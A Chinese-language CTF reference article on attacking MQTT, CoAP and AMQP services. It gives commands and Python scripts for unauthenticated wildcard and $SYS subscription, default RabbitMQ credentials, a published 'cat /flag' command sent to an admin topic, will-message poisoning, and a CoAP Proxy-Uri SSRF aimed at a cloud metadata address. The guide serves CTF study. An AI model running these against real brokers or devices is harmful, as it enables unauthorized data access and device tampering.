---
title: CTF Web - IoT 协议面：MQTT / CoAP / AMQP 未授权与报文构造
categories: ["web"]
topics:
  - MQTT 报文与固定头
  - Remaining Length 变长编码
  - 通配符订阅与 $SYS
  - WebSocket MQTT
  - CoAP 报文与 Block 选项
  - AMQP / RabbitMQ 管理面
signals:
  - mqtt
  - mosquitto
  - coap
  - "1883"
  - "sec-websocket-protocol: mqtt"
  - "$sys"
  - amqp
  - "5672"
load_when: 目标暴露 1883/8883/9001/5683/5672 等端口，或前端出现 mqtt/coap 字样、WebSocket 子协议为 mqtt 时加载。
---
# IoT 协议面：MQTT / CoAP / AMQP 未授权与报文构造

> **适用版本**: MQTT 3.1.1（OASIS Standard）/ MQTT 5.0；CoAP RFC 7252 + RFC 7959；Mosquitto 2.x；paho-mqtt 1.6–2.x；libcoap 4.3
> **最后更新**: 2026-12-04
> **覆盖**: MQTT 固定头与 LEB128、CONNECT/SUBSCRIBE 字节结构、`#` 与 `$SYS` 未授权订阅、WebSocket MQTT、CoAP 报文与 Block 选项、AMQP 管理面
> **参考**: 见文末「参考来源」

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 端口出现 `1883`（MQTT）、`8883`（MQTT/TLS）、`9001`/`8083`（MQTT over WebSocket）、`5683`（CoAP）、`5672`/`15672`（AMQP / RabbitMQ 管理）。
- 题面出现 broker、topic、publish/subscribe、传感器上报、mosquitto、emqx 等词。
- 前端 JS 出现 `mqtt.connect(`、`mqtt://`、`ws://…/mqtt`、`coap://`，或握手带 `Sec-WebSocket-Protocol: mqtt`。
- 抓包见到 `0x10`/`0x30`/`0x82` 开头的短二进帧，或 UDP 载荷首字节 `0x40`/`0x41`/`0x51`。
- HTTP 只有一个"实时监控面板"——数据源往往是同机的 1883/9001。

### 5 分钟检查清单

```bash
# 1) 端口与 NSE 指纹
nmap -Pn -p1883,8883,9001,8083,5683,5672,15672 --script mqtt-subscribe <TARGET>
# 2) 未鉴权订阅所有主题（# 不含 $ 前缀）
mosquitto_sub -h <TARGET> -p 1883 -t '#' -v -d --timeout 8
# 3) broker 自身主题必须单列
mosquitto_sub -h <TARGET> -p 1883 -t '$SYS/#' -v --timeout 5
# 4) WebSocket 通道：必须带子协议 mqtt
curl -i -N --max-time 5 -H 'Connection: Upgrade' -H 'Upgrade: websocket' \
  -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' \
  -H 'Sec-WebSocket-Protocol: mqtt' http://<TARGET>:9001/mqtt
# 5) CoAP 资源发现 / 6) RabbitMQ 管理面默认口令
coap-client -m get 'coap://<TARGET>/.well-known/core'
curl -s -u guest:guest 'http://<TARGET>:15672/api/overview' | head -c 400
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| `-t '#'` 连接成功但无输出 | broker 活着且匿名放行，只是当前无消息；改订 `$SYS/#`、`flag`、`ctf/#` |
| CONNACK 返回 `0x05` | 未授权：需要凭据，转爆破或前端 JS 硬编码 |
| 订阅成功但 SUBACK 为 `0x80` | `allow_anonymous` 放行连接但 ACL 拒该 topic，按业务前缀猜 |
| TCP 能连、发 CONNECT 无响应 | 可能是 8883（TLS）或 9001（WS），换 `mqtts://` / `ws://` |
| 9001 返回 400 并提到子协议 | WS-MQTT，缺 `Sec-WebSocket-Protocol: mqtt` 时直接拒绝升级 |
| 5683/udp 回 `0x60`/`0x40` 小包 | CoAP 服务，先打 `/.well-known/core` |
| 15672 是 RabbitMQ 登录页 | 默认 `guest:guest`，`/api/queues` 里常有 flag |

## 核心知识点

### 1. 固定头与 Remaining Length

固定头第 1 字节高 4 位是报文类型、低 4 位是标志位；第 2 字节起是 **Remaining Length**，LEB128 变长编码（低 7 位数据、最高位表示续字节），最多 4 字节，上限 268 435 455。

| 类型值 | 报文 | 首字节 | 标志位 |
| --- | --- | --- | --- |
| 1 | CONNECT | `0x10` | 全 0 |
| 3 | PUBLISH | `0x3X` | DUP / QoS(2bit) / RETAIN |
| 4–7 | PUBACK/PUBREC/PUBREL/PUBCOMP | `0x40`/`0x50`/`0x62`/`0x70` | PUBREL 固定 `0010` |
| 8 / 9 | SUBSCRIBE / SUBACK | `0x82` / `0x90` | SUBSCRIBE 必须 `0010` |
| 10 / 11 | UNSUBSCRIBE / UNSUBACK | `0xA2` / `0xB0` | UNSUBSCRIBE 必须 `0010` |
| 12–14 | PINGREQ / PINGRESP / DISCONNECT | `0xC0`/`0xD0`/`0xE0` | 全 0 |

实测编码：`0→00`、`127→7f`、`128→80 01`、`321→c1 02`、`16383→ff 7f`、`16384→80 80 01`、上限 `ff ff ff 7f`。这条编码是"长度恒等性"漏洞的温床：解析器若只读 1 字节、允许 5 字节、或允许非最短编码，"多出来的字节"就变成下一个报文，打的是 broker 而非应用。

### 2. CONNECT 字节结构与 CONNACK 返回码

可变头 = 协议名（长度前缀 + `MQTT`）+ 协议级别（3.1.1 为 `0x04`，5.0 为 `0x05`）+ 连接标志 + Keep Alive(2 字节)。标志字节 bit7→bit0：`User Name(0x80) Password(0x40) Will Retain(0x20) Will QoS(0x18) Will Flag(0x04) Clean Session(0x02) Reserved(必须0)`。

实测最小匿名 CONNECT（cid=`ctf`，keepalive 60）：`10 0f 0004 4d515454 04 02 003c 0003 637466`；带账号口令时标志为 `0xc2`，载荷顺序为 client id → will topic/msg → username → password。遗嘱消息在异常断线时由 broker 代发，把 Will topic 设成别人的状态主题再断线即可"投毒"。

CONNACK 固定 4 字节 `20 02 <SessionPresent> <RC>`：`0x00` 接受、`0x01` 版本不支持、`0x02` client id 被拒、`0x03` 服务不可用、`0x04` 账号口令错、`0x05` 未授权。SUBACK 载荷逐条返回授予的 QoS（`0x00/0x01/0x02`）或 `0x80` 失败。

### 3. 通配符、`$` 主题与未授权面

- `+` 匹配单层，`#` 匹配多层且必须是末段；`sport/+` 不匹配 `sport` 但匹配 `sport/`。
- 规范强制：以通配符开头的过滤器不得匹配以 `$` 开头的主题名，因此 `#` 收不到 `$SYS/*`，必须显式订阅 `$SYS/#`。
- `$SYS/` 是事实标准前缀，含 broker 版本、连接数、订阅数，偶含集群与认证插件信息。
- 鉴权分两层：CONNECT 层（`allow_anonymous true`）与 ACL 层（`acl_file`）。mosquitto 手册写明"未配置认证选项时默认完全不认证"。
- 常见业务主题：`flag`、`ctf/flag`、`devices/<id>/telemetry`、`chat/<room>`、`admin/command`。拿到写权限往 `admin/command` 发指令常能触发执行。

### 4. CoAP 报文与 Block 选项

固定 4 字节头 `Ver(2)|T(2)|TKL(4) | Code(8) | MessageID(16)`，其后是 Token（TKL 字节）、TLV 选项、`0xFF` 载荷标记 + 载荷。Ver 恒 1；T：0=CON、1=NON、2=ACK、3=RST；TKL 合法 0–8。Code 写作 `c.dd`：请求 `0.01` GET、`0.02` POST、`0.03` PUT、`0.04` DELETE；响应 `2.05` Content、`4.04` Not Found。

选项用 delta 编码 `(delta<<4)|length`，值为 13 时后跟 1 字节减 13、14 时后跟 2 字节减 269。

| 选项号 | 名称 | 说明 |
| --- | --- | --- |
| 3 / 7 | Uri-Host / Uri-Port | 虚拟主机、端口 |
| 11 / 15 | Uri-Path / Uri-Query | 路径段、查询段，可重复 |
| 12 / 17 | Content-Format / Accept | 0 文本、40 link-format、41 xml、42 octet-stream |
| 23 / 27 | Block2 / Block1 | 响应 / 请求分块（RFC 7959） |
| 35 / 39 | Proxy-Uri / Proxy-Scheme | 代理请求，SSRF 面 |

Block 值 = `NUM<<4 | M<<1 | SZX`，块大小 `2^(SZX+4)`，SZX=6 即 1024 字节，`NUM=0,M=1,SZX=6` 编码为 `0x0e`。`GET /.well-known/core` 返回 `application/link-format` 资源清单（`</sensors>;ct=40`），是 CoAP 的目录爆破替身。实测请求 `41 01 1234 01 bb 2e77656c6c2d6b6e6f776e 04 636f7265`（`0x41` = Ver1/CON/TKL=1）。

### 5. WebSocket MQTT 与 AMQP

规范第 6 章：MQTT 报文必须放在 WebSocket 二进制帧中；一个 WS 帧可含多个或半个 MQTT 报文；客户端必须在 `Sec-WebSocket-Protocol` 提供 `mqtt`，服务端回选值也必须是 `mqtt`。端口多为 mosquitto 9001、EMQX 8083，路径 `/mqtt`、`/ws`。CTF 常只开 80/443 把 MQTT 藏在反代后，普通 HTTP 扫描看不到。

AMQP 0-9-1 以 `AMQP\x00\x00\x09\x01` 开头，但 CTF 几乎不必自己拼帧：直接打 15672 管理插件，`/api/overview`、`/api/queues`、`/api/exchanges` 即可读消息体；还能 `POST /api/exchanges/%2F/amq.default/publish` 注入消息。`guest:guest` 默认仅限本机，外网可连通常意味着配置放宽。

## 攻击链与解题流程

### Step 1：确认协议与鉴权层

```bash
nmap -Pn -sV -p1883,8883,9001,8083,5683,5672,15672 <TARGET>
```

1883 拒连 → 试 8883（`mosquitto_sub --insecure -p 8883`）与 9001/8083（WS）；UDP 5683 用 `nc -vz` 会假阴性，直接上 `coap-client`。

### Step 2：匿名连接并枚举主题

```bash
mosquitto_sub -h <TARGET> -p 1883 -t '#' -v -d --timeout 6
mosquitto_sub -h <TARGET> -p 1883 -t '$SYS/#' -v --timeout 6
```

报 `not authorised` → 需凭据；报 `bad user name or password` → 口令错。

### Step 3：无客户端时裸 socket 打 CONNECT

```python
import socket
s = socket.create_connection(("<TARGET>", 1883), timeout=5)
s.sendall(bytes.fromhex("100f00044d5154540402003c0003637466"))  # 匿名 CONNECT, cid=ctf
print(s.recv(16).hex())   # 期望 20020000；第 4 字节 05 即需授权
```

这一步能绕开所有客户端库版本不兼容的环境问题。

### Step 4：订阅通配符并取 flag

```bash
mosquitto_sub -h <TARGET> -p 1883 -t 'flag' -t 'ctf/#' -t 'admin/#' -v --timeout 10
mosquitto_pub -h <TARGET> -p 1883 -t 'admin/command' -m 'cat /flag'   # 有写权限时
```

SUBACK 回 `0x80` → ACL 生效，去 HTTP 面板的 JS 里找 topic 常量再猜前缀。

### Step 5：走 WebSocket 通道

```bash
curl -i -N --max-time 4 -H 'Connection: Upgrade' -H 'Upgrade: websocket' \
  -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' \
  -H 'Sec-WebSocket-Protocol: mqtt' http://<TARGET>:9001/mqtt
```

见 `101` 且响应回 `Sec-WebSocket-Protocol: mqtt` 后，用 `websocat --binary ws://<TARGET>:9001/mqtt` 或下面的 Python 模板发二进制帧（opcode `0x2`，文本帧会被断连）。

### Step 6：CoAP 与 AMQP

```bash
coap-client -m get 'coap://<TARGET>/.well-known/core'
coap-client -m put -e 'on' 'coap://<TARGET>/actuator'
curl -s -u guest:guest 'http://<TARGET>:15672/api/queues' | python -m json.tool | head -40
```

`4.04` 说明路径错，回 link-format 清单逐个试；超时先确认 UDP 未被丢。

## 常见变体与绕过

- **只开 TLS 端口**：`--insecure -p 8883`，自签证书先关校验再谈内容。
- **认证在前端不在 broker**：面板要登录但 1883 匿名开放，优先直连协议端口。
- **ACL 前缀陷阱**：`pattern read %u/#` 表示只能读同名前缀，任取用户名连通常可用；`%c`（client id）可控时同理。
- **`$SYS` 泄露线索**：`$SYS/broker/version` 给出 Mosquitto 版本，据此选已知 CVE。
- **遗嘱消息伪造**：`Will Flag=1` + `Will Retain=1`，把遗嘱 topic 设为受害设备状态主题，断线即投毒。
- **CoAP 分块绕过**：Block1 切片上传，只查首块的代理会放过后续块；Block2 让服务端分段吐 flag。
- **CoAP Proxy-Uri 当 SSRF**：`Proxy-Uri: coap://169.254.169.254/` 视实现而定，**需实测**。

## 工具与脚本模板

零依赖 MQTT 客户端（不装 paho 也能跑）：

```python
import socket, sys

def rl(n):
    out = bytearray()
    while True:
        b, n = n % 128, n // 128
        if n: b |= 0x80
        out.append(b)
        if not n: return bytes(out)

def s(x):
    b = x.encode()
    return len(b).to_bytes(2, "big") + b

def connect(cid="ctf", user=None, pwd=None):
    flags, pl = 0x02, s(cid)
    if user is not None: flags |= 0x80
    if pwd is not None: flags |= 0x40
    if user is not None: pl += s(user)
    if pwd is not None: pl += s(pwd)
    body = s("MQTT") + bytes([4, flags]) + (60).to_bytes(2, "big") + pl
    return b"\x10" + rl(len(body)) + body

def subscribe(pid, topic, qos=0):
    body = pid.to_bytes(2, "big") + s(topic) + bytes([qos])
    return b"\x82" + rl(len(body)) + body

def readpkt(f):
    h = f.recv(1)
    if not h: return None, b""
    mult, val = 1, 0
    while True:
        b = f.recv(1)[0]
        val += (b & 0x7F) * mult
        if not b & 0x80: break
        mult *= 128
    buf = b""
    while len(buf) < val:
        buf += f.recv(val - len(buf))
    return h[0], buf

host, port = sys.argv[1], int(sys.argv[2])
sk = socket.create_connection((host, port), timeout=6)
sk.sendall(connect())
t, body = readpkt(sk)
print("CONNACK", t and hex(t), body.hex())
if len(body) > 1 and body[1] != 0:
    sys.exit("refused rc=%d" % body[1])
for i, topic in enumerate(["#", "$SYS/#", "flag", "ctf/#", "admin/#"], 1):
    sk.sendall(subscribe(i, topic))
sk.settimeout(3)
for _ in range(300):
    try:
        t, body = readpkt(sk)
    except socket.timeout:
        break
    if t is None: break
    if t >> 4 == 3:                     # PUBLISH
        n = int.from_bytes(body[0:2], "big")
        print("[PUB]", body[2:2 + n].decode(errors="replace"), "=>", body[2 + n:][:300])
```

WS 版只需把 `connect()` 的字节包成二进制帧 `b"\x82" + rl(len(p)) + p`（客户端帧必须掩码，见 knowledge/web-websocket.md）。

CoAP 请求生成器（代替 `coap-client`）：

```python
def opt(delta, length):
    return bytes([(delta << 4) | length])          # 仅 delta/length < 13
def coap_get(path, mid=0x1234, token=b"\x01"):
    out, prev = b"", 0
    hdr = bytes([0x40 | len(token), 0x01]) + mid.to_bytes(2, "big") + token
    for seg in path.strip("/").split("/"):
        s = seg.encode()
        out += opt(11 - prev, len(s)) + s
        prev = 11
    return hdr + out
print(coap_get(".well-known/core").hex())          # 4101123401bb2e… 与实测一致
```

## 易错点与验证

| 易错点 | 如何确认假设 |
| --- | --- |
| 订阅 `#` 就以为收全了 | `#` 按规范不匹配 `$SYS/*`，必须另订 `$SYS/#` |
| 把 Remaining Length 当定长字段 | 用 `ff 7f`(16383) 与 `80 80 01`(16384) 验证解析边界 |
| 以为连不上就是没开 | 试 8883/9001/8083，以及 `mqtts://`、`ws://` |
| WS 握手 400 就放弃 | 少了 `Sec-WebSocket-Protocol: mqtt`，规范要求两端都回 `mqtt` |
| 用文本帧发 MQTT | 规范要求二进制帧，文本帧会被直接断连 |
| CONNACK `0x05` 当成 broker 挂了 | 那是"未授权"，broker 活着，需要凭据或 ACL 绕过 |
| 认为 SUBACK `0x80` 是协议错误 | 它是"订阅被拒"，ACL 生效；换 topic 而不是换协议 |
| 把 CoAP 当 TCP 打 | CoAP 走 UDP 5683，`nc -vz` 假阴性 |
| Block 选项值当块大小 | 块大小 `2^(SZX+4)`，`0x0e` 表示 NUM=0/M=1/SZX=6 → 1024 字节 |

## 进阶方向

- **长度字段不一致型攻击**：非最短编码、超 4 字节、与实际长度不符，针对 broker 解析器差分，与 HTTP desync 同源（见 knowledge/web-http2-desync.md）。
- **MQTT 5.0 新面**：`User Properties`、`Subscription Options`、`Response Topic`、共享订阅 `$share/<group>/<topic>`。
- **桥接与集群**：`$SYS/broker/cluster/*`、`bridge` 配置泄露上游地址与凭据，可横向到真实数据面。
- **CoAP Observe（RFC 7641）**：`Observe=0` 持续吐数据，配合 Block2 做慢速外带。
- **固件侧**：拿到凭据后回固件解包找硬编码主题与密钥（见 knowledge/pwn-iot-firmware-emulation.md）。

## 参考来源

- [MQTT Version 3.1.1 (OASIS Standard)](https://docs.oasis-open.org/mqtt/mqtt/v3.1.1/os/mqtt-v3.1.1-os.html) — 访问于 2026-12-04
- [MQTT Version 5.0 (OASIS Standard)](https://docs.oasis-open.org/mqtt/mqtt/v5.0/os/mqtt-v5.0-os.html) — 访问于 2026-12-04
- [RFC 7252: The Constrained Application Protocol (CoAP)](https://www.rfc-editor.org/rfc/rfc7252) — 访问于 2026-12-04
- [RFC 7959: Block-Wise Transfers in CoAP](https://www.rfc-editor.org/rfc/rfc7959) — 访问于 2026-12-04
- [RFC 6690: CoRE Link Format](https://www.rfc-editor.org/rfc/rfc6690) — 访问于 2026-12-04
- [HackTricks: 1883 - Pentesting MQTT (Mosquitto)](https://hacktricks.wiki/en/network-services-pentesting/1883-pentesting-mqtt-mosquitto.html) — 访问于 2026-12-04
- [mosquitto.conf(5) manual](https://mosquitto.org/man/mosquitto-conf-5.html) — 访问于 2026-12-04
- [MQTT specification overview (mqtt.org)](https://mqtt.org/mqtt-specification/) — 访问于 2026-12-04